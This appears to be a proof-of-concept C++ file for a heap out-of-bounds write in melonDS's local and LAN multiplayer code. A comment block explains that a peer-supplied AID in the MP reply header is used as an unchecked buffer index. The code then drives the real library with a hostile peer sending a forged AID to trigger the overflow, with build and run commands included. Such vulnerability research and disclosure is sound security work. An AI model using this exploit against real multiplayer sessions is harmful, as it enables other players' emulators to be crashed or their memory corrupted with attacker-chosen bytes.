// PoC: MP reply AID is used as an unvalidated slot index -> OOB write
//
// LocalMP::RecvReplies() (src/net/LocalMP.cpp:345-349):
//
//     if (pktheader.Length)
//     {
//         u32 aid = (pktheader.Type >> 16);
//         FIFORead(inst, 1, &packets[(aid-1)*1024], pktheader.Length);
//         ret |= (1 << aid);
//     }
//
// The caller's buffer is Wifi::MPClientReplies, u8[15*1024] (src/Wifi.h:240),
// valid for aid 1..15. Neither implementation (LocalMP nor LAN) bounds-checks
// aid, which arrives from a peer-controlled packet header field.
//
// LAN::RecvReplies() (src/net/LAN.cpp:1075-1076) has the identical bug with
// aid read straight off the network: a hostile client in a LAN multiplayer
// session sends an MP reply with Type = 2 | (aid<<16) and every other peer
// executes this memcpy with the forged index. aid=0 -> (0-1)*1024 wraps to a
// ~4 GB offset (wild write / crash); aid in 16..~150 -> controlled heap
// overflow past the 15KB buffer with up to 1024 attacker-chosen bytes.
//
// This PoC drives the real LocalMP code path in libcore.a: instance 1 plays
// MP host (sends CMD, then RecvReplies), instance 2 is the hostile peer that
// calls SendReply() with a forged aid (argv[1], default 20).
//
// Run:    ASAN_OPTIONS=detect_leaks=0 ./poc_lan_aid 20
// Expect: AddressSanitizer heap-buffer-overflow WRITE inside
//         LocalMP::RecvReplies / LocalMP::FIFORead.
//
// Build (from the repository root):
//   clang++ -std=c++17 -pthread -fsanitize=address,undefined -I melonDS/src \
//     poc/poc_lan_aid.cpp poc/platform_shim.cpp \
//     melonDS/src/net/LocalMP.cpp build-asan/src/libcore.a -o poc_lan_aid

#include "types.h"
#include "net/LocalMP.h"

#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <thread>

using namespace melonDS;
using namespace melonDS::Platform;

namespace
{

constexpr u64 kTimestamp = 1000;
constexpr int kPayloadLen = 512;

u8* MPClientReplies;                // same size as Wifi::MPClientReplies

void hostilePeer(LocalMP* mp, int inst, u16 forgedAid)
{
    // wait for the host to announce itself with a CMD frame
    std::this_thread::sleep_for(std::chrono::milliseconds(100));

    u8 payload[kPayloadLen];
    memset(payload, 0x41, sizeof(payload));

    // hostile call: forged AID in the reply header's upper Type bits
    int sent = mp->SendReply(inst, payload, kPayloadLen, kTimestamp, forgedAid);
    printf("peer: SendReply(aid=%u) -> %d bytes queued\n", forgedAid, sent);
}

}

int main(int argc, char** argv)
{
    u16 forgedAid = (argc > 1) ? (u16)atoi(argv[1]) : 20;

    LocalMP mp;

    const int hostInst = 1;
    const int peerInst = 2;

    mp.Begin(hostInst);
    mp.Begin(peerInst);

    // host announces the CMD frame so MPHostinst points at us
    u8 cmd[16];
    memset(cmd, 0, sizeof(cmd));
    mp.SendCmd(hostInst, cmd, sizeof(cmd), kTimestamp);

    std::thread peer(hostilePeer, &mp, peerInst, forgedAid);

    MPClientReplies = new u8[15 * 1024];   // matches Wifi::MPClientReplies
    memset(MPClientReplies, 0, 15 * 1024);

    // MP host loop: collect replies for the clients we commanded
    for (int i = 0; i < 100; i++)
    {
        u16 mask = mp.RecvReplies(hostInst, MPClientReplies, kTimestamp, 0xFFFF);
        if (mask) { printf("host: got reply mask 0x%04x\n", mask); break; }
    }

    peer.join();

    // diagnostic (in-bounds only): did a reply land at all?
    bool found = false;
    for (int i = 0; i < 15 * 1024; i++)
        if (MPClientReplies[i] == 0x41) { found = true; break; }
    printf("diag: reply content within buffer=%d\n", found);

    printf("no crash -- not vulnerable\n");
    return 0;
}
